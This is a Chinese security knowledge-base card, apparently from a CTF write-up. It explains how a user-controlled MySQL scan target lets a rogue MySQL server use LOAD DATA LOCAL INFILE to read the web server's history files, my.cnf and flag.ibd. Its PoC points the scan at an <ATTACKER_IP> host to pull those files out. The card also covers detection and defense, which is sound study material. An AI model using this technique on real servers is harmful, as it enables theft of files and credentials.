---
id: web-generic-sqli-weak-scan-target-host-rogue-mysql-history-ibd-read
title: 弱口令扫描/数据库探测功能 target_ip:target_port 可控：自建恶意 MySQL 服务端下发 LOAD DATA LOCAL INFILE 反读 Web 服务器文件，读 ~/.mysql_history（HiStOrY_V2_ 历史）与 .bash_history/my.cnf/flag.ibd 取 flag
type: scenario
domain: web
path: web/generic/sqli
technique: weak-scan-target-host-rogue-mysql-client-file-read
tags:
- mysql
- sqli
- rogue-server
- local-infile
- file-read
- weak-password-scan
- mysql-history
- ibd
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1333
  verified_at: '2026-12-16T21:23:17+08:00'
  notes: 已对照原文与 17 张截图（12-17 逐张核对）验证：weak_scan 源码 target_ip/target_port 参数、agent_port=8123、agent.py 监听 localhost:8123、Rogue-MySql-Server 回传 ~/.mysql_history（\x02HiStOrY_V2_ 头，create table flag/update flag set flag 明文）、~/.bash_history（/home/dc2-user/ctf_web_2 与 vim views.py）、my.cnf datadir=/var/lib/mysql、flag.ibd 二进制内 flag 均与截图一致；卡片未写入 flag 明文与比赛名，无来源 URL/作者/文章 ID，domain 与 path 首段一致（web/generic/sqli），affected_versions 未设正确（文章无版本声明）；dedup 自命中 1 条，related 为已控 DB 地址/Adminer/蜜罐/Rogue MySQL 读源码 UDF 等其他入口与后链，判 new 成立。原文未给触发请求完整行，卡片已注明 PoC 按源码整理、confidence medium。另一题（flask 事件循环 eval 注入）合并入既有 verified 卡 ctf-web-python-eval-handler-suffix-hash-comment-arbitrary-call-flask-session-decode，skip 理由成立。
url: /docs/web/generic/sqli/web-generic-sqli-weak-scan-target-host-rogue-mysql-history-ibd-read/
draft: false
kb_aliases:
- 弱口令扫描被反打读文件
- 可控 target_ip target_port rogue mysql
- 恶意 MySQL 服务端读 mysql_history
- Rogue-MySql-Server 读客户端文件
- LOAD DATA LOCAL INFILE 读 flag.ibd
- MySQL 客户端历史文件 HiStOrY_V2_
---

## 一句话结论

Web 应用提供“对 `target_ip:target_port` 做 MySQL 弱口令扫描/连通性探测”的功能，且后端作为 MySQL 客户端主动连接用户指定的地址时，攻击者把目标填成自己的机器并启动恶意 MySQL 服务端，握手后由服务端主动下发 `LOAD DATA LOCAL INFILE '<路径>'`（协议包 0xFB），客户端（MySQLdb/pymysql 等驱动）会把 Web 服务器本地文件回传；据此依次读 `~/.mysql_history`（文件头 `\x02HiStOrY_V2_`，明文记录执行过的 SQL，直接看到 `create table flag`/`update flag set flag='...'`）、`~/.bash_history`（工作目录与 `vim views.py` 等线索）、`/etc/mysql/my.cnf`（`datadir=/var/lib/mysql`）以及 `/var/lib/mysql/<db>/<table>.ibd`（InnoDB 表空间二进制直接含行数据），拿到 flag。

## 原理

- **方向相反的文件读取**：`LOAD DATA LOCAL INFILE` 由服务端向客户端发请求（0xFB + 路径），本意是导入客户端文件；当“数据库服务端”由攻击者控制时，攻击者可点名任意路径并收到客户端回传内容——读的是连接发起方（Web 服务器）上的文件。
- **入口：可控连接目标**：本例源码 `weak_scan()` 取请求参数 `target_ip`/`target_port`（另有 `agent_port=8123` 的扫描 agent）并用 MySQLdb 向该地址连接尝试弱口令/探测；把 `target_ip` 指向攻击者公网 IP、端口 3306 即可让目标服务器作为 MySQL 客户端连到伪造服务端。原文备注 `agent.py` 中 `Process_name` 需含 `mysqld`、端口写 3306，改源码后运行 `Rogue-MySql-Server` 脚本即可。
- **为何读历史文件有奇效**：MySQL 命令行客户端把执行过的语句写入 `~/.mysql_history`，文件以 `\x02HiStOrY_V2_` 开头、语句间以 `\_040` 等转义；运维建表/改 flag 的 SQL 明文在内，直接泄露 flag 值与库表信息。
- **读源码与配置**：`~/.bash_history` 暴露 `/home/dc2-user/ctf_web_2/app/main/views.py` 等源码路径和操作轨迹；读 `views.py` 得知 flag 在 `security` 库 `flag` 表；`/etc/mysql/my.cnf` 的 `datadir=/var/lib/mysql` 定位数据文件；最后读 `/var/lib/mysql/security/flag.ibd`，InnoDB 表空间以近似明文存行记录，字符串搜索即可见 flag。

## 触发条件

- 应用存在把用户可控的 `host:port` 作为 MySQL 目标的功能（弱口令扫描、数据库存活探测、连通性测试等）；
- 目标后端驱动（MySQLdb/pymysql/旧版 mysqli 等）允许 local_infile；
- 目标能出网连到攻击者监听的 3306（或任意指定端口）；
- Web 进程对目标路径有读权限（`~/.mysql_history`、`~/.bash_history`、`/etc/mysql/my.cnf`、`/var/lib/mysql/...` 通常可读或需按权限确认）。

## 利用步骤

1. 审计/黑盒找到可控 `target_ip`、`target_port` 的扫描接口（本例 `weak_scan` 参数），确认后端以 MySQL 客户端连接该目标。
2. 在公网 VPS 上运行 Rogue-MySql-Server 类脚本（按原文修改：Process_name 含 mysqld、端口 3306），配置要读取的文件路径。
3. 调用扫描接口令 `target_ip=<VPS>`、`target_port=3306`，触发目标连接；恶意服务端完成握手后下发 `LOAD DATA LOCAL INFILE`，日志打印回传文件内容。
4. 依次读取：`~/.mysql_history`（找建表/更新 flag 的 SQL 直接拿 flag）→ `~/.bash_history`（找源码路径）→ 源码 `views.py`（确认 flag 在 `security.flag`）→ `/etc/mysql/my.cnf`（datadir）→ `/var/lib/mysql/security/flag.ibd`（二进制中提取 flag）。
5. 将回传内容保存后 grep/strings 提取明文。

## PoC

```text
# 1) 攻击者侧起伪造 MySQL 服务端（Rogue-MySql-Server 风格，下发 LOAD DATA LOCAL INFILE）
python2 rogue_mysql_server.py   # 监听 3306，读取路径列表见下
# 2) 让目标弱口令扫描功能连接攻击者
GET /...?target_ip=<ATTACKER_IP>&target_port=3306 HTTP/1.1
Host: target

# 3) 回传文件（在恶意服务端日志中查看 Result: "..."）
~/.mysql_history                  # \x02HiStOrY_V2_ 开头，SQL 明文（含 flag）
~/.bash_history                   # 命令历史，暴露 /home/dc2-user/ctf_web_2/app/main/views.py
/etc/mysql/my.cnf                 # datadir=/var/lib/mysql
/var/lib/mysql/security/flag.ibd  # InnoDB 数据文件，字符串含 flag
```

原文未给出完整请求行，target_ip/target_port 参数名取自原文贴出的 `weak_scan` 源码片段；PoC 为按原文整理。

## 变体与关联

- 变体：入口换成其他“用户可控数据库地址”功能（安装向导、数据库查询工具、连接测试按钮），同样被反打。
- 关联：`web-generic-sqli-db-endpoint-controllable-rogue-mysql-source-read-udf`（可控 DB 地址→rogue MySQL 读源码拿密码→UDF 提权）、`web-generic-sqli-tinyshop-reinstall-dbhost-rogue-mysql-localfile-read`（重装向导 dbhost）、`web-generic-sqli-mysql-load-data-infile-file-read`（LOAD DATA 原理）、`file-read-mlocate-ibd-credential-harvest`（.ibd 直读恢复数据）。
- 边界：驱动禁用 local_infile（新版 JDBC 默认 `allowLoadLocalInfile=false` 等）时读不到；目标无出网或强制白名单数据库地址时失效。

## 检测与防御

- 检测：扫描/探测接口的 target_ip 指向外部地址；目标主机出向 3306 连接；应用日志/流量出现服务端主动 0xFB LOCAL INFILE 请求包及随后的大块回传；主机侧 `mysqld` 类扫描进程异常读取 `~/.mysql_history` 等文件。
- 防御：弱口令扫描等探测功能禁止用户自定义任意目标（白名单内网资产）；后端驱动关闭 local_infile；扫描任务与生产同机部署时隔离运行账号、限制读权限；敏感历史文件权限收紧（`~/.mysql_history` 0600）；限制服务器出站 3306；不要把 flag/凭据明文写进可读的 SQL 历史。
